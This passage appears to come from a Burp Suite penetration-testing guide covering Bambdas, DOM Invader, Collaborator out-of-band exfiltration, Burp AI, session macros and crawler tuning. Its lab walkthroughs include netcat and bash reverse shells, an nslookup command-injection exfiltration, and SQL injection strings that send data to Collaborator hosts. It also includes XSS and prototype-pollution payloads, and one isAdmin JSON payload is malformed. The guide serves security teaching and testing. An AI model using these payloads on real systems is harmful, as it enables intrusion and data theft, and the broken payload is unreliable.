Bambdas are Java lambda expressions that run inline in Burp Suite. They replace most custom extensions for HTTP-history triage: instead of clicking through checkbox filters, you write a small Java snippet that Burp compiles on the fly. Five types exist: table filters (control which rows appear in proxy history, logger, or site map), custom columns (add new columns to those tables to surface data you care about), match and replace rules (modify requests/responses passing through the proxy), custom actions (extract, transform, or act on data in Repeater), and custom scan checks (active and passive scan checks written in Java). Table filters work in both editions; all other types require Professional. They use the Montoya API — the key objects are `ProxyHttpRequestResponse` and `Utilities` (site-map scripts also get `SiteMapNode`). PortSwigger maintains a script library at github.com/PortSwigger/bambdas, and the BApp Store has an AI Bambda Generator that drafts a Bambda from a plain-English description using Burp AI (needs Burp AI credits). Since release 2025.9, custom scan checks can also be written in Java through the Montoya API.

```
Loading a Bambda:
  To load a filter:
    1. Go to Proxy > HTTP history.
    2. Click the filter bar at the top to open the HTTP history filter window.
    3. Go to the Script mode tab.
    4. Paste your code and click Apply & close.

  To add a custom column:
    1. Go to Proxy > HTTP history.
    2. Click the options menu (vertical icon above the table) → Add custom column.
    3. Paste your code and click Apply.

  To debug: use the Bambda output console — anything logged with
  logging.logToOutput(...) appears there.

  Site map scripts:
    1. Target > Site map → click the filter bar → Site map filter window.
    2. Click Script mode → Load (from your Bambda library) or New > From template.
    3. Write your script in Java → Apply to compile and test.
    Burp compiles the script and applies it to every item already logged
    in the site map, and to any future items. You can convert filter
    settings to a script as a starting point (click "Convert to script"
    at the bottom of the Site map filter window).
    Keyboard shortcuts: Save Ctrl+S / Cmd+S, Save as Ctrl+Shift+S,
    Create new script Ctrl+N.

Example 1 — simple HTTP filter Bambda (3XX + session cookie):
```java
//////////////////////////////
// SECTION: Entrance checks //
//////////////////////////////
// No response received, not logging it
if (!requestResponse.hasResponse()) {
    return false;
}

/////////////////////////////////////
// SECTION: Final filtering checks //
/////////////////////////////////////

// store the response object in a variable for easier usage
var response = requestResponse.response();

return response.isStatusCodeClass(StatusCodeClass.CLASS_3XX_REDIRECTION) &&
       response.hasCookie("session");
```
  It checks a response exists, verifies a 3XX status code, and checks the
  session cookie is set. A Bambda filter returns a boolean: true shows the
  row, false hides it. Standard Java libraries work inside the filter —
  java.util.regex, java.util.Base64, even logic to parse JSON/XML bodies in
  real time. Bambda filters maintain high throughput even on multi-gigabyte
  state files, where complex regex UI filters make the UI hang.

Example 2 — capture POST requests and save them for SQLMap:
```java
//////////////////////////////
// SECTION: Entrance checks //
//////////////////////////////
// Check if the request is POST
if (!requestResponse.request().method().equalsIgnoreCase("POST")) {
    return false;
}

// Check if the request body is not empty
if (requestResponse.request().body().length() == 0) {
    return false;
}

// NOTE: Uncomment only if scope is defined or nothing will be shown
// if (!requestResponse.request().isInScope()) {
//     return false;
// }

//////////////////////////////////
// SECTION: Request persistance //
//////////////////////////////////
// Get the raw request data to allow running sqlmap like
// `sqlmap -r <request file>`
var request_data = requestResponse.request().toString();

//////////////////////////////
// SECTION: Create filename //
//////////////////////////////
// Get the path and normalize it dropping any "/"
var normalized_path = requestResponse.request().pathWithoutQuery()
                      .replace("/", "_");

// Get the eventually present query parameters and extract their names only
var normalized_query_params = "";

var separated_query_params = requestResponse.request().query().split("&");

for(var param : separated_query_params) {
 normalized_query_params += param.split("=")[0].toLowerCase() + "-";
}

// Drop the eventually present last "-" in the query parameters
if(normalized_query_params.endsWith("-")) {
    normalized_query_params = normalized_query_params.substring(
      0,
      normalized_query_params.length() - 1
    );
}

// This will result in a format like:
//   Real URL:         example.com/api/test?parameter1=1&parameter2=0
//   Normalized path:  example.com_api_test.parameter1-parameter2.req
var filename = requestResponse.request().headerValue("Host") + "_" +
  normalized_path +
  (
    normalized_query_params.length() != 0
    ? "." + normalized_query_params
    : ""
  ) + ".req";

// Save the request data to a file
// NOTE: The file is by default stored into the Burp working directory
OutputStream out = new FileOutputStream(new File(filename));

out.write(request_data.getBytes());

out.close();

// Return true to log this request
return true;
```
  Then run sqlmap -r <request file> against the saved file.

Example 3 — PII filter Bambda:
```java
// Bambda Filter: Detects potential Indian PII (PAN Card & Aadhaar patterns)
// To be used in Burp Proxy or Logger Bambda filter tab
String body = requestResponse.response().bodyToString();
boolean hasPAN = body.matches(".*[A-Z]{5}[0-9]{4}[A-Z]{1}.*");
boolean hasAadhaar = body.matches(".*[0-9]{4} [0-9]{4} [0-9]{4}.*");
return hasPAN || hasAadhaar;
```

PortSwigger's own workshop exercises (what to practise):
  Exercise A: Proxy History Intelligence — build a custom column that
  extracts the X-Cache header, so you can see at a glance which responses
  came from the cache versus the origin, plus a companion filter that keeps
  only cache hits.
  Exercise B: JWT Triage — build a filter that keeps only requests carrying
  a JWT, and a custom column that Base64url-decodes the token's header
  segment and surfaces its alg claim, so weak algorithm configurations
  stand out without opening a single request.
  Exercise C: Custom Scan Checks (Professional only) — write two scan-check
  Bambdas that report issues Burp's built-in scanner does not: a passive
  check that raises an issue when a response leaks information, and an
  active check that injects a payload and confirms a finding from the
  response, each with a meaningful name, severity, confidence, and detail.
```

## 31. DOM XSS and prototype pollution with DOM Invader

DOM Invader is a browser tool installed in Burp Suite's built-in Chromium browser. It detects DOM XSS and other client-side vulnerabilities (prototype pollution, DOM clobbering) by automatically instrumenting JavaScript sources and sinks. It ships with Burp and only needs to be enabled. It adds a tab to the browser's DevTools panel that lets you: identify controllable sinks in real time (including context — attribute, HTML, URL, JS — and applied sanitization); log, edit and resend postMessage() web-messages, or let the extension mutate them automatically; detect client-side prototype-pollution sources and scan for gadget-to-sink chains, generating PoCs on the fly; find DOM clobbering vectors (e.g. id/name collisions that overwrite global variables); fine-tune behaviour via a rich Settings UI (custom canary, auto-injection, redirect blocking, source/sink lists).

```
Enabling it and the canary:
  1. Open Proxy → Intercept → Open Browser (Burp's embedded browser).
  2. Click the Burp Suite logo (top-right). If hidden, click the jigsaw-piece first.
  3. In the DOM Invader tab, toggle Enable DOM Invader ON and press Reload.
  4. Open DevTools (F12 / Right-click → Inspect) and dock it.
     A new DOM Invader panel appears.

  A canary is a random marker string (e.g. xh9XKYlV) that DOM Invader
  tracks. You can copy it and manually inject it in parameters, forms,
  WebSocket frames, web-messages, etc.; use Inject URL params / Inject
  forms buttons to open a new tab where the canary is appended to every
  query key/value or form field automatically; search for an empty canary
  to reveal all sinks regardless of exploitability (great for
  reconnaissance). Burp 2024.12 introduced Canary settings (Burp-logo →
  DOM Invader → Canary): randomize or set a custom string (helpful for
  multi-tab testing or when the default value appears naturally on the
  page), copy the value; changes require Reload. Use a distinct canary —
  avoid common strings like test, otherwise false positives occur. Disable
  heavy sinks (eval, innerHTML) temporarily if they break page
  functionality. Combine with Burp Repeater & Proxy — replicate the browser
  request/response that produced a vulnerable state and craft final exploit
  URLs. Remember frame scope — sources/sinks are displayed per browsing
  context; vulnerabilities inside iframes might need manual focus. Export
  evidence: right-click the DOM Invader panel → Save screenshot.

postMessage testing:
  The Messages sub-tab records every window.postMessage() call, showing
  origin, source, and data usage. Modify & resend: double-click a message,
  edit data, and press Send (Burp Repeater-like). Auto-fuzz: enable
  Postmessage interception → Auto-mutate in settings to let DOM Invader
  generate canary-based payloads and replay them to the handler. Field
  meanings: origin — whether the handler validates event.origin; data —
  payload location (if unused, the sink is irrelevant); source —
  iframe/window reference validation, often weaker than strict-origin
  checking.

Prototype pollution — the full workflow:
  Prototype pollution: every JavaScript object shares a hidden parent, and
  if an attacker can reach that parent through a name like __proto__, one
  write changes what EVERY object appears to contain — including objects
  the code has not created yet. A recursive merge walks for (const key in
  source) and copies each key into a target; if __proto__ is copied, the
  prototype is polluted.

  Enable under Settings → Attack types → Prototype pollution (disabled by
  default to avoid interfering with the target site's functionality; click
  Reload after enabling). Workflow:
  1. Browse – DOM Invader flags pollution sources (__proto__, constructor,
     prototype) found in URL/query/hash or JSON web-messages.
  2. Test – click Test to open a PoC tab where Object.prototype.testproperty
     should exist:
     let obj = {};
     console.log(obj.testproperty); // → 'DOM_INVADER_PP_POC'
     In the console, create a new object (let myObject = {};) and confirm
     it inherited testproperty via the prototype chain.
  3. Scan for gadgets – DOM Invader bruteforces property names and tracks
     whether any end up in dangerous sinks (e.g. innerHTML).
  4. Exploit – when a gadget-sink chain is found an Exploit button appears
     that chains source + gadget + sink to trigger alert.
  Advanced settings (cog icon): Remove CSP / X-Frame-Options to keep
  iframes workable during gadget scanning; scan techniques in separate
  frames to avoid __proto__ vs constructor interference; disable techniques
  individually for fragile apps.

Pollution vectors and gadget payloads (manual, when DOM Invader is not enough):
  Key syntaxes — try ALL of them, and both client-side (DOM Invader
  gadget scan) and server-side (status/JSON reflection):
    __proto__[x]=1
    __proto__.x=1
    constructor[prototype][x]=1
    constructor.prototype.x=1

  Common gadgets for DOM XSS:
    innerHTML gadget:   ?__proto__[innerHTML]=<img/src/onerror=alert(1)>
    jQuery $.html():     ?__proto__[html]=<img/src/onerror=alert(1)>
    transport URL gadget (analytics scripts):
                         ?__proto__[transport_url]=data:,alert(1)//
    Sanitizer bypass via prototype pollution:
                         ?__proto__[allowedTags]=<script>
                         ?__proto__[tagName]=IMG

  Confirm a hit: the positive signal is a polluted property surviving on
  the prototype, then a gadget firing. Client-side: after the payload,
  ({}).polluted (or Object.prototype.polluted) returns your value in the
  console. Two-stage proof: (1) show pollution lands, (2) show a gadget
  consumes it (DOM-XSS sink, RCE via template/child_process, or auth flag
  like isAdmin).

Privilege escalation via prototype pollution (server-side, Cobalt lab):
  The lab's securityLog function used node.extend to concatenate two JSON
  objects — node.extend is vulnerable to prototype pollution, which pollutes
  the credentials DB and bypasses the checkAdmin function. Payload, sent as
  an unauthenticated user to the admin/check_url route:
```json
{, "__proto__":{, "isAdmin":true, }, }
```
  Steps: send the POST request to admin/check_url in Burp with this payload,
  Content-Type: application/json, and remove the value of the admin_session
  cookie. Before pollution the guest credentials are
  {"username":"guest", "password":"pass123", "cookie": "..."}; after
  pollution they become {"username":"guest", "password":"pass123",
  "cookie": "...", "isAdmin":true} — then navigate to the URL downloader
  section and the checkAdmin check is bypassed. After gaining admin access
  the lab chained to command injection (the route passed the URL to exec
  without argument escaping) and a reverse shell:
  ;`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 127.0.0.1 4444 >/tmp/f` #
  (The semicolon breaks/separates the wget command.)

RCE in Kibana via prototype pollution (CVE-2019-7609):
  Kibana versions <5.3.13, >=6.4.0 <6.4.3 — arbitrary code execution in the
  Timelion visualizer. Paste in Timelion:
  .es(*).props(label.__proto__.env.AAAA='require("child_process").exec("bash -c \'bash -i>& /dev/tcp/127.0.0.1/6666 0>&1\'");//')
  .props(label.__proto__.env.NODE_OPTIONS='--require /proc/self/environ')
  This sets two environment variables via prototype pollution and uses a
  bash reverse shell. Start the Netcat listener, run the payload in Timelion,
  then navigate to Canvas to spawn a new process and get the reverse shell.

DOM XSS via prototype pollution using DOM Invader (Cobalt lab steps):
  1. Find a source to add arbitrary properties to the global Object.prototype.
  2. Identify a gadget property that allows execution of arbitrary JavaScript.
  3. Combine these to call alert().
  4. Open Burp Suite → Proxy > Intercept → Open browser.
  5. Click the top-right extension → open DOM Invader → turn on:
     - DOM Invader
     - Prototype pollution
  6. Reload the browser after updating the settings.
  7. Open the vulnerable lab application → Inspect elements → DOM Invader tab.
  8. Observe the prototype pollution alert and start the scan for gadgets.
  9. The scan opens a new window with the result — the application is
     vulnerable. In that window, open Inspect → DOM Invader tab.
  10. Click on Exploit to perform the XSS attack.

DOM clobbering (also in DOM Invader):
  Toggle Attack types → DOM clobbering. DOM Invader monitors dynamically
  created elements whose id/name attributes collide with global variables
  or form objects (<input name="location"> → clobbers window.location).
  An entry is produced whenever user-controlled markup leads to variable
  replacement. The same root cause as prototype pollution and mutation XSS
  (mXSS): two components disagree about what a string of bytes means.
  A sanitiser parses input, decides it is safe, and hands back a string —
  but when the browser re-parses that string into the page it becomes
  executable markup. DOM Invader is split into Main / Attack Types / Misc /
  Canary categories; Misc includes redirect prevention (block client-side
  redirects so the sink list is not lost), breakpoint before redirect
  (pause JS just before redirect for call-stack inspection), and inject
  canary into all sources.

Mutation XSS (mXSS) — beats a sanitiser:
  A sanitiser parses the input, decides it is safe, and hands back a
  string — but when the browser re-parses that string into the page, it
  becomes executable markup. The cleaner passes a string as safe; the
  browser's re-serialisation differs from the sanitiser's check. Test by
  submitting markup that survives sanitisation but mutates on re-parse
  (classic vectors involve <noscript>, <style>, <math>/<svg> namespace
  confusion, and <form><math><mtext> chains). This is a distinct class
  from reflected/stored/DOM XSS.
```

## 32. Advanced Collaborator exfiltration: DNS, OOB SQLi, SMTP

Blind injection gives you execution but no visible output. The fix is to make the server look up a domain whose subdomain is built from the command's output, so the data rides inside the DNS query that reaches Burp Collaborator. DNS resolution is almost always permitted even on locked-down hosts, so it is a reliable channel when nothing else gets out — and it works from deep inside, past firewalls that only allow DNS.

```
DNS exfiltration of command output (PortSwigger lab, exact walkthrough):
  The injection point is the feedback email parameter; the response is
  still blind ({}).
  Send POST /feedback/submit to Repeater, set the email parameter to:
  email=test@test.com||nslookup `whoami`.BURP-COLLABORATOR-SUBDOMAIN||

  The backticks are command substitution: the shell runs whoami first
  and drops its output in place, so the name actually looked up becomes
  <the-username>.BURP-COLLABORATOR-SUBDOMAIN. (Backticks are the older
  form; $(whoami) does the same thing.) The || pair wraps it exactly as
  in the time-delay lab — the leading || runs our command when the
  application's original command fails, and the trailing || keeps the
  rest of the line a harmless branch — and nslookup performs the DNS
  lookup that carries the username to Collaborator.

  Select the placeholder, right-click, choose "Insert Collaborator payload"
  so Burp fills in a unique Collaborator subdomain, then send it.
  Open the Collaborator tab → Poll now. The server's lookup arrives as a
  DNS interaction; select it and look at Description → DNS query → Raw.
  The first label of the queried domain is the output of whoami.

  The DNS label limits (critical): each DNS label (one dot-separated piece
  of the name) is at most 63 characters and 253 for the whole name, and a
  label may contain only letters, digits, and hyphens. Short, simple output
  like a username fits cleanly. Output with spaces, slashes, or newlines
  is not a valid label, and anything past those length limits either makes
  the lookup fail or gets cut off — so real exfiltration base64- or
  hex-encodes the data and splits it across several lookups before putting
  it in the subdomain. Exfiltrate secrets over DNS the same way — file
  contents, environment variables, or credentials, one chunk at a time,
  encoded into subdomains.

OOB SQL injection exfiltration by database:
  The general pattern: craft a query that concatenates the data you want
  into a hostname, then use a function that performs a network lookup:
  FUNCTION('subdomain.' || (SELECT-DATA-QUERY) || '.attacker-domain.com').

  MSSQL — xp_dirtree (the king of OOB): Microsoft SQL Server is the king
  of this technique because it has native functions to interact with the
  file system and UNC paths.
  -- OOB validation (does the server call out at all?):
  '; DECLARE @h varchar(8000); SELECT @h = 'master'+'.burp123.burpcollaborator.net'; EXEC master..xp_dirtree @h; --
  -- Result in Collaborator: a DNS interaction for master.burp123...

  -- Data exfiltration (put the data in the subdomain):
  '; DECLARE @data varchar(1024); SELECT @data = (SELECT user_name()); DECLARE @target varchar(1024); SELECT @target = '\\'+@data+'.burp123.burpcollaborator.net\foo'; EXEC master..xp_dirtree @target; --
  -- Result in Collaborator: a DNS query for dbo.burp123.burpcollaborator.net
  -- Stolen data: dbo (the database owner)

  -- Short form:
  DECLARE @p varchar(1024); SELECT @p=(SELECT SYSTEM_USER); EXEC('master..xp_dirtree "\\'+@p+'.your-collab.net\a"');
  -- MSSQL DNS exfil variant:
  ...; EXEC master..xp_dirtree '\\COLLAB\x'

  MySQL — LOAD_FILE with UNC (Windows only): requirements — the MySQL
  server must run on Windows, and secure_file_priv must be empty (disabled).
  -- Validation + exfil:
  ' UNION SELECT 1, LOAD_FILE(CONCAT('\\\\', (SELECT version()), '.burp123.burpcollaborator.net\\a.txt')), 3, 4 -- -
  -- Short form:
  SELECT LOAD_FILE(CONCAT('\\\\',(SELECT user()),'.your-collab.net\\a'));
  -- Blind SQLi DNS exfil (MySQL):
  ... AND (SELECT LOAD_FILE('\\\\COLLAB\\x'))

  Oracle:
  SELECT DBMS_LDAP.INIT((SELECT user FROM dual) || '.your-collab.net') FROM dual
  -- Also: UTL_HTTP.REQUEST, UTL_INADDR.GET_HOST_ADDRESS
  -- Blind XXE-style OOB (Oracle EXTRACTVALUE):
  EXTRACTVALUE(xmltype('<?xml ...<!DOCTYPE root [<!ENTITY % x SYSTEM "http://COLLAB">'), '/l')

  PostgreSQL: COPY ... FROM PROGRAM / COPY ... TO PROGRAM variants and
  dblink are the documented OOB routes.

SMTP exfiltration via Collaborator:
  The Collaborator service also runs SMTP/SMTPS listeners. Anywhere an
  application sends email to an address you control, the message lands in
  Collaborator — including the content. Practical use: password-reset /
  invitation / "share" flows. Put your Collaborator address (e.g.
  anything@<your-id>.oastify.com — Collaborator accepts mail for its
  subdomains) into a forgot-password or invite-user field; the application
  sends the reset email to Collaborator, and the reset token/link appears
  in the recorded SMTP interaction. Same principle as DNS exfil: the
  channel is the application's own outbound mail, and the token is read
  from the Collaborator interaction, not from any response.

Long exfil chains and triage notes:
  - Chunking: base64/hex-encode, split into ≤63-char labels, one lookup
    per chunk, reassemble in order (number the chunks in the label, e.g.
    01.<chunk>.collab — chunk numbering is standard practice for
    multi-lookup exfiltration).
  - DNS Analyzer BApp (SEC Consult): with 20+ Collaborator DNS interactions
    it computes a Kaminsky status (POOR/GOOD/GREAT) from source-port and
    DNS-ID standard deviation, direction bias, and port-difference bits —
    relevant when assessing the target's DNS resolver weakness itself.
  - Triage reminder: DNS-only hits are weak evidence (a proxy or mail
    gateway in the chain may have resolved the name); an HTTP(S) hit
    carrying method + headers is strong evidence. One fresh payload per
    input, record request + timestamp, poll, inspect, repeat with a new
    payload, correlate with the app's processing, then establish impact.
  - AI note (2026.11): AI explanations are now available on Collaborator
    DNS interactions via Burp AT.
```

## 33. Burp AI (real, Professional 2025.2+)

Burp AI is real. PortSwigger introduced it in Burp Suite Professional 2025.2 (release 2025.2.3) as "a powerful set of AI features designed to enhance your security testing workflow" — available only in Professional. It does NOT replace the tester; it augments manual work. All AI features are fully optional (Settings > AI → tick "Disable AI features"). Every AI-powered tool or extension interaction deducts AI credits from your balance — 10,000 free AI credits on signup, equivalent to $5 worth of AI requests. Credits belong to one user, cannot be shared or pooled across a team, unused credits expire 12 months after purchase, and your balance can briefly go below zero because Burp checks it before each request and deducts afterwards. As of release 2026.11, Explainer, Burp AI in Repeater, and Explore Issue now create tasks in Burp AT (the credit-balance button moved to Burp AT → Usage menu → Configure), and AI explanations are available in more locations, including HTTP editors, WebSocket message editors, Scanner issue advisories, and Collaborator DNS interactions.

```
The documented feature set (PortSwigger docs, verified July–Oct 2026):
  1. Explore Issue — autonomously investigates vulnerabilities identified
     by Burp Scanner, like a human pentester: attempting exploits,
     identifying additional attack vectors, building proof-of-concept
     payloads, mapping escalation paths, and summarizing findings so you
     can validate and demonstrate impact. Click Explore issue in Burp AT
     on a scan issue's Advisory tab; Burp AT opens and starts
     investigating automatically using the issue details and evidence as
     context. Existing Burp AI explore tasks remain on the Dashboard.
     Cost (third-party estimate): 400–1,000 AI credits per run
     (about €0.20–€0.50) — Explore Issue spends credits faster than
     Explainer.
  2. Explainer — highlight any part of a Repeater message and get an
     AI-generated explanation of headers, cookies, JavaScript functions,
     or other components, without leaving Burp. In 2026.11: select text,
     right-click → Explain selected text; the explanation appears in a
     Burp AT task.
  3. Burp AI in Repeater — run your own prompts against a Repeater tab,
     e.g. to analyze a request or suggest next steps. In 2026.11 this is
     replaced by Explore messages from Repeater: with a Repeater tab open,
     click Explore request in Burp AT to open the prompt dialog.
  4. AI-enhanced scanning — starts with Broken Access Control
     false-positive reduction: Burp enhances Broken Access Control checks
     by filtering out false positives before reporting them. (DAST:
     AI-enhanced scanning automatically investigates issues found during
     a scan to see if they can be reproduced and exploited, using evidence
     from Burp Scanner to plan targeted validation steps, then displays
     results on the issue detail page with an impact analysis and manual
     reproduction steps.)
  5. AI-powered recorded login sequences — Burp generates recorded login
     sequences automatically, saving setup time and eliminating human error.
  6. AI-powered extensions via the Montoya API — enhance existing
     extensions with AI. Enable per extension: Extensions > Installed >
     Use AI. AI use is disabled for extensions by default.
  7. AI-powered custom actions in Repeater — adds AI analysis to the
     custom actions you run on HTTP messages.
  8. AI Bambda Generator (BApp Store) — drafts a Bambda from a
     plain-English description using Burp AI (needs Burp AI credits).

Burp AT — the agentic layer:
  Burp AT is agentic AI driving Burp's own tools (public beta in
  Professional; available in Burp Suite DAST Enterprise Edition since the
  November 5, 2026 announcement, bringing autonomous tests for web
  applications and APIs, including tenant, authorization, and
  business-logic issues). PortSwigger's enterprise page distinguishes
  agentic penetration testing from vulnerability scanning as complementary
  coverage. The official PortSwigger MCP Server BApp connects an external
  AI client to Burp (listener binding, tool approvals, configuration-edit
  tools).

Privacy warning — the part that matters for client work:
  Burp AI sends selected data to PortSwigger's infrastructure. Practical
  rules: built-in AI, an extension using the Montoya AI API, and an
  external assistant connected through MCP are three different systems —
  review each separately; Explore Issue is active exploration that can
  attempt to leverage an issue, access sensitive data, discover more
  surface, and identify escalation paths — use synthetic lab data only
  unless explicitly approved; an explanation is not verification of a
  vulnerability; AI false-positive reduction requires correct role,
  session, and expected-policy context; inspect every action AI proposes
  before it runs; never enable AI features on a client engagement without
  checking the engagement's data-handling rules first.
```

## 34. Advanced session handling: macros, token refresh, anti-CSRF

Modern apps issue short-lived tokens, CSRF tokens, or re-authenticate mid-flow, so a naively replayed Intruder/Repeater request goes stale. Session handling rules built from macros replay a recorded sequence automatically before or during another tool's requests, substituting the freshly captured token/cookie so long automated runs do not die on the first expired session.

```
How rules work (structure):
  A session handling rule has three parts: Scope (which tools and URLs it
  applies to), Conditions/actions (what to do), Order (rules run top to
  bottom). Find them under Settings → Sessions → Session handling rules.
  Actions:
  Use cookies from Burp's cookie jar   – keep the session cookie updated
                                        across tools
  Set a specific cookie or parameter value – insert a known token
  Check session is valid               – detect an expired session by
                                        looking at a response
  Run a macro                          – perform a login or fetch a fresh token
  Run a post-request macro             – do something after each request,
                                        e.g. refresh
  Invoke a Burp extension              – custom signing, header computation
  Burp keeps a cookie jar of cookies seen in traffic from Proxy, Scanner,
  Repeater, etc. By default the jar updates from Proxy and Scanner; a
  session rule can enable it for Intruder or Repeater so those tools use
  the latest cookie automatically.

Macro with regex extraction (the standard pattern):
  Macro Recorder (Settings → Sessions → Macros → Add), pick requests
  from proxy history, e.g.:
    Request 1: GET  /login            → extract hidden field csrf_token="(.*?)"
    Request 2: POST /login            → username=tester1 & password=****** & csrf_token=<from request 1>
    Result:    302 → /dashboard and Set-Cookie: sid=... (new session cookie goes in the cookie jar)
  In the macro editor you configure parameters: which values to take from
  the PREVIOUS response (e.g. the CSRF token from the form, extracted with
  a regular expression or by name) and which to take from the macro's
  original request. Test the macro in the editor to see the final response
  shows a logged-in page.

  Session rule to use it:
    1. Add rule → action "Run a macro" → select the login macro.
    2. Add action "Check session is valid" → condition looks at a response
       for a logged-in marker (e.g. the text "Log out" or "My account").
    3. If invalid → run the macro, then retry the request. If still invalid
       after the macro, Burp can stop the scan — this protects you from
       testing a login page for an hour.

  CSRF token refresh macro:
    1. Recorder → record the login + navigate-to-page sequence.
    2. Define macro that GETs the page, extracts the CSRF token via regex.
    3. Set the macro to run before every Intruder/Scanner request.
    4. Map extracted token to the csrf_token parameter.
  Multi-step auth (OTP apps, consent screens): chain macros — step 1 gets
  session, step 2 submits OTP, step 3 completes flow.

Token refresh flow (OAuth/JWT-heavy apps):
  1. Macro: POST /auth/refresh with the refresh-token, extract access_token
     from the response (regex or JSON).
  2. Session-handling rule: "run macro before request" on scope,
     "update header Authorization: Bearer $token".
  3. Now Intruder/Scanner run for hours without a 401 cascade.
  For OAuth/JWT heavy apps, combine session handling with the JWT Editor
  extension: macro re-fetches the token, JWT Editor signs it, Intruder
  uses the fresh signed token. Keeps attack payloads from dying mid-run.

The hard case — per-request token inside an XML/SOAP body:
  Scenario: a web service API where every endpoint except login required a
  session token in the SOAP body; a fresh id was issued for each request,
  and a wrong session id logged the user out. Burp does not support setting
  values of XML parameters in Scanner mode, and the token changed with
  every request — so they wrote a Jython session-handling extension:
```python
from burp import IBurpExtender
from burp import ISessionHandlingAction
from burp import IParameter
import re

class BurpExtender(IBurpExtender, ISessionHandlingAction):
    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        callbacks.setExtensionName("Webservice session token extractor and repeater")
        callbacks.registerSessionHandlingAction(self)
        return

    def performAction(self, currentRequest, macroItems):
        requestInfo = self._helpers.analyzeRequest(currentRequest)
        headers = requestInfo.getHeaders()
        cookieList = self._callbacks.getCookieJarContents()
        msgBody = currentRequest.getRequest()[requestInfo.getBodyOffset():]
        m_response = macroItems[0].getResponse()
        macro_response = self._helpers.analyzeResponse(m_response)
        macro_response_body = self._helpers.bytesToString(m_response[macro_response.getBodyOffset():])
        sess_id = re.findall(r'<sessionId>(.*)</sessionId>', macro_response_body)
        msg = self._helpers.bytesToString(msgBody)
        msg = re.sub(r'(<sessionId>).*(</sessionId>)', r'\1' + "".join(sess_id) + r'\2', msg)
        msgBody = self._helpers.stringToBytes(msg)
        message = self._helpers.buildHttpMessage(headers, msgBody)
        currentRequest.setRequest(message)
        return
```
  Setup steps:
  1. Burp configured with Jython standalone jar (2.7b1 recommended).
  2. Save the code as a .py file, load the extension in Burp.
  3. Load Custom Logger or Logger++ to see the actual requests the
     Scanner sends (they do not appear in Proxy history).
  4. Create a session handling macro that performs the login request.
  5. Configure a session handling rule: Rule action → Add → "Run a macro"
     → select the macro → select the last option "After running the macro
     invoke a Burp Extension Handler" → choose
     "web-service session token extractor and repeater".
  6. Scope tab: deselect all tools except Scanner, suite scope.
  7. Send the request to Intruder first, clear preselected insertion
     points, add your own fuzzing points (avoid selecting the session id —
     it will be overwritten), then right-click → "active scan defined
     insertion point".
  Caveat: every request is accompanied by another login request, so the
  request count doubles — a test needing 100 requests makes 200. Expect
  a slow scan.

  Bonus trick from the same article (SOAP-UI through Burp): SOAP-UI could
  not make an SSL request because Burp's CA was not in Java's cert store
  ("Peer not authenticated"). Fix: Proxy → Options → Proxy Listeners
  (Edit) → Request Handling → select Force use of SSL; then in SOAP-UI
  change the endpoint from https to http, port 443
  (e.g. soap action host:443/?WSDL) and it works.
```

## 35. Advanced scan config: SPAs, recorded logins, crawler tuning

```
SPAs and modern JavaScript apps (PortSwigger best practices):
  - For ALL SPAs: set Crawling > Crawl strategy to "Most complete".
  - For SPAs that use fragments (#): also set Crawling > Discovery logic >
    "Application uses fragments for routing" to Yes.
  - If coverage is your priority: choose "Balanced" or "Deep" preset
    scan configurations.
  - Static modern web apps: pick a preset by scan frequency —
    Lightweight, Fast, Balanced, or Deep.
  - Static legacy web apps (no JavaScript, simple auth):
    set Crawling > Crawl strategy to "Fastest"; activate the toggle for
    Embedded Browser > "Stop the embedded browser using the GPU".
  - To reduce scan time: adjust Crawling > Crawl limits > Maximum crawl time.
    (The example settings described have a crawl duration of 2h 30m.)
  Burp's crawler depends on application behaviour and configuration;
  achieving comprehensive coverage requires explicit scope rules,
  authentication setup, and crawl-limit tuning — default settings may not
  reach all endpoints without tuning. Your project requires testing
  JS-heavy SPAs where the crawler must follow browser-observed navigation,
  form interactions, and fragment-routed paths using an embedded Chromium
  browser.

Scope for SPAs/APIs:
  Scope settings control which URLs Burp Scanner can crawl and audit; only
  in-scope URLs are scanned. If you scan an app with a backend API (such
  as an SPA), add the API host to the scope. For simple cases use URL
  prefixes (simple mode); for complex scenarios (specific paths, port
  ranges) use regex patterns (Advanced mode).

Authentication and recorded logins:
  - Simple login forms (single-step HTML, no redirect to out-of-scope
    domains such as SSO): use standard login credentials.
  - Recorded login sequences: for SSO and complex authentication flows.
    PortSwigger recommends using a recorded login sequence even for sites
    that use simple username/password auth — recorded logins enable the
    pre-scan check to confirm authentication is working and provide
    troubleshooting, and support the status checker, which makes scans
    faster and deeper.
  - Only ONE login mechanism per scan: if both credentials and a recorded
    sequence are supplied, Burp uses the recorded login (credentials are
    ignored). Application logins apply to crawling; you cannot specify
    them for "Audit selected items" scans (these do not crawl).

  Status checker (configure when you add a recorded login):
    The status checker looks in your specified URL for confirmation that
    only appears if you are logged in. It enables the scanner to maintain
    authentication efficiently, making scans much faster and deeper.
    Confirmation text options: plain text, XPath, or CSS selectors.
    Examples:
      Plain text:   Welcome back
      CSS selector: a[href="/account"]
      XPath:        //button[text()='Log out']
    CSS selectors are generally shorter — prefer CSS when both are available.
    Find them in browser DevTools: right-click element → Inspect →
    right-click highlighted code → Copy > Copy selector.

  Validating recorded logins:
    1. Click Pre-scan check at the top of the Site page.
    2. Expand the results → Recorded logins tab → Review replay.

  Speed rules:
    - Burp's browser replays login actions multiple times during a scan —
      do not include unnecessary steps in the sequence.
    - Use static authentication headers or cookies if possible.
    - Make sure user accounts allow multiple concurrent logins.
    - MFA without a fallback static account or fixed code cannot be
      reliably handled in unattended scans; recorded logins may block
      or slow scans.

Crawler tuning (practitioner steps):
  1. Target tab → right-click a host in the site map → Spider this host.
  2. Use default configuration first; review scope → OK.
  3. Customizing for deep mapping (defaults miss AJAX calls, form
     submissions, parameter-driven navigation):
     - Project options → Spider → Advanced.
     - Increase Maximum link depth (e.g. 6) to explore nested directories.
     - Enable Process forms to submit dummy values automatically.
     - Set Number of threads to 10 for faster crawling (beware of rate limiting).
     - Add custom headers (e.g. Authorization: Bearer <token>) under
       Spider → Advanced → Custom request headers.
     - Define login credentials (form-based or NTLM) so the crawler can
       access authenticated areas.
     - For API endpoints: add an in-scope URL prefix like
       https://target.com/api/ under Target → Scope → Add URL.
     - For a React app with /graphql, force the crawler to include POST
       requests: Spider → Advanced → Submit forms/requests → Include POST.

Throttling and accuracy trade-offs:
  - Faster crawling (more threads, "Fastest" strategy) = more coverage per
    hour but more noise, more rate-limiting, and more risk of breaking the
